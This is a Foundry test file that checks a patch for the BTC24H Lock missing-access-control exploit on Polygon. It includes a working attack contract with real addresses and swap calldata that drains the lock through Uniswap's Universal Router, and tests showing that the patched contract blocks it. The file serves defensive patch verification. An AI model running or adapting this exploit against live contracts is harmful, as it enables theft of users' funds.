// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../tokenhelper.sol";

// Patch verification for the BTC24H Lock (Polygon, Dec 2024) missing access control.
//
// The fix (patch/fix.diff): claim() gets the contract's own, previously unused onlyOwner
// modifier. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/Lock.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-12-BTC24H_exp --match-path test/BTC24H_patch.sol -vv

interface ILockP {
    function claim() external;
    function owner() external view returns (address);
    function getClaimDetails() external view returns (uint256 amount, uint256 releaseDate, bool claimed);
}

interface IUniversalRouterP {
    function execute(bytes calldata commands, bytes[] calldata inputs, uint256 deadline) external payable;
}

address constant P_LOCK = 0x968e1c984A431F3D0299563F15d48C395f70F719;
address constant P_UNIVERSAL_ROUTER = 0xec7BE89e9d109e7e3Fec59c222CF297125FEFda2;
address constant P_USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
address constant P_WBTC = 0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6;
address constant P_BTC24H = 0xea4b5C48a664501691B2ECB407938ee92D389a6f;
address constant P_ATTACKER = 0xDE0A99Fb39E78eFd3529e31D78434f7645601163;

/// The DeFiHackLabs AttackContract from test/BTC24H_exp.sol, unchanged apart from names.
contract BTC24HAttacker {
    function start() public {
        ILockP(P_LOCK).claim();
        TokenHelper.transferToken(P_BTC24H, P_UNIVERSAL_ROUTER, 10_000_000_000_000_000_000_000);

        bytes[] memory inputs = new bytes[](1);
        inputs[0] =
            hex"000000000000000000000000de0a99fb39e78efd3529e31d78434f764560116300000000000000000000000000000000000000000000021e19e0c9bab2400000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000a00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002bea4b5c48a664501691b2ecb407938ee92d389a6f002710c2132d05d31c914a87c6611c10748aeb04b58e8f000000000000000000000000000000000000000000";
        IUniversalRouterP(P_UNIVERSAL_ROUTER).execute(hex"00", inputs, block.timestamp + 1 hours);

        TokenHelper.transferToken(P_BTC24H, P_UNIVERSAL_ROUTER, 100_000_000_000_000_000_000_000);
        inputs[0] =
            hex"000000000000000000000000de0a99fb39e78efd3529e31d78434f764560116300000000000000000000000000000000000000000000152d02c7e14af6800000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000a00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002bea4b5c48a664501691b2ecb407938ee92d389a6f0027101bfd67037b42cf73acf2047067bd4f2c47d9bfd6000000000000000000000000000000000000000000";
        IUniversalRouterP(P_UNIVERSAL_ROUTER).execute(hex"00", inputs, block.timestamp + 1 hours);
    }
}

contract BTC24HPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x968e1c984a431f3d0299563f15d48c395f70f719.hex";
    uint256 constant LOCKED = 110_000 ether;
    // Lock.owner (slot 1). The sparse anvil_state.json never captured it (the original PoC does
    // not read it); this is the real on-chain value (eth_getStorageAt; set only in the
    // constructor), the same value the overlay's storageOverrides gives the Playground.
    address constant LOCK_OWNER = 0x88538ab036824F5B8B904f3e3c6015D125AA629E;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 65_560_669 - 1);
        vm.label(P_LOCK, "Lock");
        vm.label(P_BTC24H, "BTC24H");
        vm.label(P_USDT, "USDT");
        vm.label(P_WBTC, "WBTC");
        vm.store(P_LOCK, bytes32(uint256(1)), bytes32(uint256(uint160(LOCK_OWNER))));
    }

    function _applyPatch() internal {
        vm.etch(P_LOCK, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The anvil state already has code at the test contract's first CREATE address
    /// (CreateCollision, which also breaks the original testExploit), so deploy with CREATE2.
    function _deployAttacker() internal returns (BTC24HAttacker) {
        return new BTC24HAttacker{salt: keccak256("BTC24H_patch")}();
    }

    function _bal(address token, address who) internal returns (uint256) {
        return TokenHelper.getTokenBalance(token, who);
    }

    /// Control: on the original code any caller takes the whole lock and dumps it into the pools.
    function test_vulnerable_claimDrainsLock() public {
        uint256 usdtBefore = _bal(P_USDT, P_ATTACKER);
        uint256 wbtcBefore = _bal(P_WBTC, P_ATTACKER);

        BTC24HAttacker attacker = _deployAttacker();
        vm.prank(P_ATTACKER);
        attacker.start();

        uint256 usdtGain = _bal(P_USDT, P_ATTACKER) - usdtBefore;
        uint256 wbtcGain = _bal(P_WBTC, P_ATTACKER) - wbtcBefore;
        emit log_named_decimal_uint("vulnerable: attacker USDT gain", usdtGain, 6);
        emit log_named_decimal_uint("vulnerable: attacker WBTC gain", wbtcGain, 8);
        emit log_named_decimal_uint("vulnerable: Lock BTC24H after", _bal(P_BTC24H, P_LOCK), 18);

        assertEq(_bal(P_BTC24H, P_LOCK), 0, "lock drained");
        assertEq(usdtGain, 4_953_025_389, "USDT taken from the BTC24H/USDT pool");
        assertEq(wbtcGain, 76_433_345, "WBTC taken from the BTC24H/WBTC pool");
    }

    /// The same attack against the patched Lock reverts; nothing leaves the Lock or the pools.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 usdtBefore = _bal(P_USDT, P_ATTACKER);
        uint256 wbtcBefore = _bal(P_WBTC, P_ATTACKER);
        assertEq(_bal(P_BTC24H, P_LOCK), LOCKED);

        BTC24HAttacker attacker = _deployAttacker();
        vm.prank(P_ATTACKER);
        vm.expectRevert(bytes("Not authorized"));
        attacker.start();

        (,, bool claimed) = ILockP(P_LOCK).getClaimDetails();
        emit log_named_decimal_uint("patched: Lock BTC24H after", _bal(P_BTC24H, P_LOCK), 18);
        emit log_named_decimal_uint("patched: attacker USDT gain", _bal(P_USDT, P_ATTACKER) - usdtBefore, 6);
        emit log_named_decimal_uint("patched: attacker WBTC gain", _bal(P_WBTC, P_ATTACKER) - wbtcBefore, 8);
        assertEq(_bal(P_BTC24H, P_LOCK), LOCKED, "lock keeps all 110,000 BTC24H");
        assertFalse(claimed, "lock still unclaimed");
        assertEq(_bal(P_BTC24H, address(attacker)), 0, "attacker got no BTC24H");
        assertEq(_bal(P_USDT, P_ATTACKER), usdtBefore, "no USDT taken");
        assertEq(_bal(P_WBTC, P_ATTACKER), wbtcBefore, "no WBTC taken");
    }

    /// The patched Lock still works for its owner: too early reverts, after the release date the
    /// owner receives the full amount exactly once.
    function test_patched_ownerClaimsAfterRelease() public {
        _applyPatch();
        address owner = ILockP(P_LOCK).owner();
        assertEq(owner, LOCK_OWNER);
        (uint256 amount, uint256 releaseDate, bool claimed) = ILockP(P_LOCK).getClaimDetails();
        assertEq(amount, LOCKED);
        assertFalse(claimed);

        uint256 nowTs = block.timestamp;
        vm.warp(releaseDate - 1);
        vm.prank(owner);
        vm.expectRevert(bytes("Too early to claim"));
        ILockP(P_LOCK).claim();
        vm.warp(nowTs);

        uint256 ownerBefore = _bal(P_BTC24H, owner);
        vm.prank(owner);
        ILockP(P_LOCK).claim();
        assertEq(_bal(P_BTC24H, owner), ownerBefore + LOCKED, "owner receives the locked amount");
        assertEq(_bal(P_BTC24H, P_LOCK), 0);
        (,, claimed) = ILockP(P_LOCK).getClaimDetails();
        assertTrue(claimed);
        emit log_named_address("patched: owner", owner);
        emit log_named_decimal_uint("patched: owner claimed BTC24H", LOCKED, 18);

        vm.prank(owner);
        vm.expectRevert(bytes("Already claimed"));
        ILockP(P_LOCK).claim();
    }
}
